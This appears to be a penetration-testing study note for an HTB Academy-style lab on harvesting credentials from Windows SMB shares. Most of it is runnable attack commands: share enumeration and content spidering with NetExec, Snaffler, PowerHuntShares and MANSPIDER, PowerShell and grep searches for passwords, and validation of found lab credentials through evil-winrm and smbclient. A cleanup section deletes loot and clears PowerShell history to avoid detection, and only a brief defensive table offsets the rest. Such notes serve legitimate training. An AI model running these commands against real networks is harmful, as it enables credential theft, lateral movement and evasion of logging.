# 📂 17_Share_Credentials
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ CREDS_HUB]]

#

> [!TLDR]
> **WHEN:** You have access to a domain-joined system or valid network credentials and need to pivot or escalate via accessible SMB/CIFS shares.
>
> **FLOW:** ENUMERATE SHARES → PRIORITIZE HIGH-VALUE TARGETS (IT, Admin, Backup) → AUTOMATED SCANNING (Snaffler/NetExec) → MANUAL VERIFICATION → CREDENTIAL CHAINING
>
> **PRIMARY CHECKS:** `netexec --shares`, `Snaffler.exe`, `Invoke-HuntSMBShares`, `manspider`, `Get-ChildItem` domain pattern search
>
> **GOAL:** Discover hardcoded credentials, configuration files, and sensitive documentation hidden in network shares to facilitate lateral movement or domain compromise.

---

## 🎯 OBJECTIVE

Systematically discover and extract credentials stored in shared network resources. Corporate environments heavily rely on network shares for file storage and team collaboration, making them a goldmine for attackers. By combining automated scanners with targeted manual searches, you can uncover plaintext passwords, API keys, and configuration files inadvertently left behind by users and administrators.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Enumerate accessible shares and permissions
netexec smb 172.16.5.25 -u forend -p Klmcargo2 --shares

# Snaffler (Windows): Automated domain share scanning
Snaffler.exe -s -o results.txt

# MANSPIDER (Linux): Docker-based content searching
docker run --rm -v ./loot:/root/.manspider blacklanternsecurity/manspider 172.16.5.25 -c 'password' -u 'user' -p 'pass'
```

## Manual

### Target Assessment & Prioritization
```text
# Priority 1 (High-Value): IT$, Admin$, C$, SYSVOL, NETLOGON, Backup
# Priority 2 (Medium-Value): Finance, HR, Development, Infrastructure
# Priority 3 (Lower-Value): Marketing, Sales, Public
```

### Credential Pattern Recognition
```text
# High-Priority Keywords: password, passwd, cred, auth, token, secret, api_key
# File Extensions: .ini, .cfg, .conf, .env, .ps1, .bat, .xml, .json, .txt, .bak
# Localization: Consider non-English patterns (e.g., "passwort", "contraseña")
```

> [!CHECK]  
> **Look for:**
> - Shares with `READ` or `FULL` access for your current user.
> - Files matching `*password*`, `*config*`, `*backup*`, or `*auth*`.
> - Recent modification dates on configuration or script files.

---

# 🧭 02 — DECISION TREE

```text
                     NETWORK ACCESS ACQUIRED
                          │
                          ▼
                 Enumerate Accessible Shares
                 (netexec --shares)
                          │
                          ▼
                 Are High-Value Shares Accessible?
                 (IT, Admin, Backup, SYSVOL)
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Run Automated   Search Lower-Value
              Scanners        Shares (HR, Finance)
              (Snaffler /     │
               MANSPIDER)     ▼
                    │    Look for Documentation /
                    │    Onboarding Docs
                    ▼
                 Credentials Found?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Validate & Chain  Expand Search Patterns
              Credentials       (Regex, different extensions)
                    │
                    ▼
              Pivot to New System / Escalate
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Automated Windows Scanning

> [!WHEN]  
> You have a Windows shell and want to rapidly scan the entire domain for high-value files.

### EXPLOIT (Snaffler)
```cmd
# Basic domain share scanning with output to file
Snaffler.exe -s -o snaffler_results.txt

# Target specific computers and limit search depth
Snaffler.exe -c DC01,FILE01 -s -m KeepConfigRegexRed -d 3

# Look for specific patterns (e.g., private keys, configs)
Snaffler.exe -s -m KeepCertificateKey -f "\.(pem|key|pfx)$"
```

### EXPLOIT (PowerHuntShares)
```powershell
# Import module and run comprehensive scan with HTML report
Import-Module .\PowerHuntShares.ps1
Invoke-HuntSMBShares -Threads 100 -OutputDirectory C:\temp\hunt_results

# Analyze the generated summary_report.html for "Secrets Files" and "Critical Findings"
```

---

## Attack Vector 2 — Automated Linux Scanning

> [!WHEN]  
> You are operating from a Linux attack box and want to spider shares efficiently.

### EXPLOIT (NetExec Spider)
```bash
# Step 1: Verify share access
netexec smb 172.16.5.25 -u mendres -p 'Inlanefreight2025!' --shares

# Step 2: Spider specific share for content patterns
netexec smb 172.16.5.25 -u mendres -p 'Inlanefreight2025!' --spider IT --content --pattern "password|secret|key"

# Step 3: Search by file extension with regex
netexec smb 172.16.5.25 -u mendres -p 'Inlanefreight2025!' --spider IT --regex --pattern "password\s*=\s*['\"][^'\"]+['\"]"
```

### EXPLOIT (MANSPIDER)
```bash
# Search for multiple patterns across specific shares
docker run --rm -v ./loot:/root/.manspider blacklanternsecurity/manspider 172.16.5.25 \
    -s 'IT,Finance,HR' -c 'password|secret|key|token' -u 'mendres' -p 'Inlanefreight2025!' -t 20
```

---

## Attack Vector 3 — Manual PowerShell Domain Pattern Search (HTB Academy Method)

> [!WHEN]  
> Automated tools are blocked, noisy, or you need to find credentials formatted as `DOMAIN\username:password`.

### EXPLOIT
```powershell
# HTB Academy Preferred Method: Search for domain patterns in accessible shares
Get-ChildItem -Recurse -Include *.* \\DC01.inlanefreight.local\IT | Select-String -Pattern "INLANEFREIGHT\\"

# Expected Output Example:
# \\DC01.inlanefreight.local\IT\Tools\split_tunnel.txt:5:# Auth backup password: INLANEFREIGHT\jbader:ILovePower333###

# Search multiple shares systematically
$shares = @("\\DC01.inlanefreight.local\IT", "\\DC01.inlanefreight.local\HR", "\\DC01.inlanefreight.local\Company")
foreach ($share in $shares) {
    Write-Host "Searching $share for domain credentials..." -ForegroundColor Yellow
    Get-ChildItem -Recurse -Include *.* $share -ErrorAction SilentlyContinue | 
        Select-String -Pattern "INLANEFREIGHT\\|inlanefreight\\" -ErrorAction SilentlyContinue
}
```

---

## Attack Vector 4 — Manual Linux Mounting & Grep

> [!WHEN]  
> You want to perform deep, custom text analysis on a mounted share using native Linux tools.

### EXPLOIT
```bash
# 1. Mount the share
sudo mkdir /mnt/target_share
sudo mount -t cifs //TARGET_IP/IT /mnt/target_share -o username=mendres,password='Inlanefreight2025!'

# 2. Search for credential patterns
find /mnt/target_share -type f \( -name "*.txt" -o -name "*.ini" -o -name "*.ps1" \) -exec grep -i -E "(password|passwd|secret|key|token)" {} + 2>/dev/null

# 3. Identify large files (potential backups/dumps)
find /mnt/target_share -type f -size +100M -ls

# 4. Unmount when done
sudo umount /mnt/target_share
```

---

# 🧪 04 — VERIFICATION

After discovering potential credentials, **validate them immediately** to confirm they are active and not rotated.

```bash
# Validate via NetExec
netexec smb 172.16.5.25 -u jbader -p 'ILovePower333###'

# Validate via Evil-WinRM
evil-winrm -i 172.16.5.25 -u jbader -p 'ILovePower333###'

# Validate via SMB Client
smbclient //TARGET_IP/HR -U jbader%'ILovePower333###'
```

> [!SUCCESS]  
> The extracted credentials successfully authenticate to a new system, grant access to a restricted share, or provide elevated privileges (e.g., Domain Admin).

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Aggressive share scanning generates significant SMB traffic and file access logs (Event ID 5140). Clean up local artifacts to maintain operational security.

### Action
```powershell
# 1. Delete downloaded loot files
Remove-Item -Path C:\temp\hunt_results -Recurse -Force

# 2. Clear PowerShell history
Remove-Item (Get-PSReadlineOption).HistorySavePath -ErrorAction SilentlyContinue

# 3. Unmount any mounted shares
sudo umount /mnt/target_share
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
NETWORK SHARE HUNTING WORKFLOW
│
├── 1. Enumerate: netexec smb 172.16.5.25 -u user -p pass --shares
├── 2. Prioritize: Focus on IT, Admin, Backup, SYSVOL, NETLOGON
├── 3. Automate: Run Snaffler (Win) or MANSPIDER/NetExec (Linux)
├── 4. Refine: Manual PowerShell search for "DOMAIN\" patterns
├── 5. Validate: Test discovered credentials immediately
└── 6. Chain: Use new credentials to access restricted shares (e.g., HR)
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command |
|---|---|
| Enumerate Shares | `netexec smb 172.16.5.25 -u user -p pass --shares` |
| Snaffler Basic Scan | `Snaffler.exe -s -o results.txt` |
| PowerHuntShares | `Invoke-HuntSMBShares -Threads 100 -OutputDirectory C:\temp` |
| NetExec Spider | `netexec smb 172.16.5.25 -u user -p pass --spider SHARE --content --pattern "password"` |
| MANSPIDER | `docker run --rm -v ./loot:/root/.manspider blacklanternsecurity/manspider 172.16.5.25 -c 'password' -u 'user' -p 'pass'` |
| PS Domain Pattern Search | `Get-ChildItem -Recurse -Include *.* \\172.16.5.25\IT \| Select-String -Pattern "DOMAIN\\"` |
| Mount SMB Share (Linux) | `sudo mount -t cifs //IP/SHARE /mnt -o user=X,pass=Y` |
| Grep Mounted Share | `find /mnt -type f -name "*.txt" -exec grep -i "password" {} +` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection | Mitigation |
|---|---|---|
| Share Enumeration | High volume of SMB share access attempts (Event ID 5140) | Implement least-privilege access; regularly audit share permissions. |
| Content Scanning | Unusual file access patterns across multiple shares | Deploy Data Loss Prevention (DLP) solutions; monitor for bulk file reads. |
| Credential Discovery | Access to administrative shares (ADMIN$, C$) by non-admin users | Remove default administrative shares; enforce strict network segmentation. |
| Hardcoded Secrets | Plaintext passwords in scripts/configs on network drives | Mandate use of centralized secret management (e.g., HashiCorp Vault, Azure Key Vault). |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **Network shares are the forgotten treasure chests of the enterprise.** Users and administrators frequently leave plaintext credentials in configuration files, onboarding documents, and backup scripts because "it's just an internal share." The most effective technique is not just blind brute-forcing, but **pattern recognition**: searching for the specific `DOMAIN\username:password` format that IT staff use to document access. Always chain your findings: a credential found in the `IT` share is often the key to unlocking the restricted `HR` or `Finance` shares.

> [!TLDR]  
> **1. Enumerate Shares → 2. Prioritize High-Value Targets → 3. Automate (Snaffler/NetExec) → 4. Manual Refinement (`Select-String "DOMAIN\"`) → 5. Validate & Chain Credentials.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ CREDS_HUB]]  ·  Manual home → [[README]]

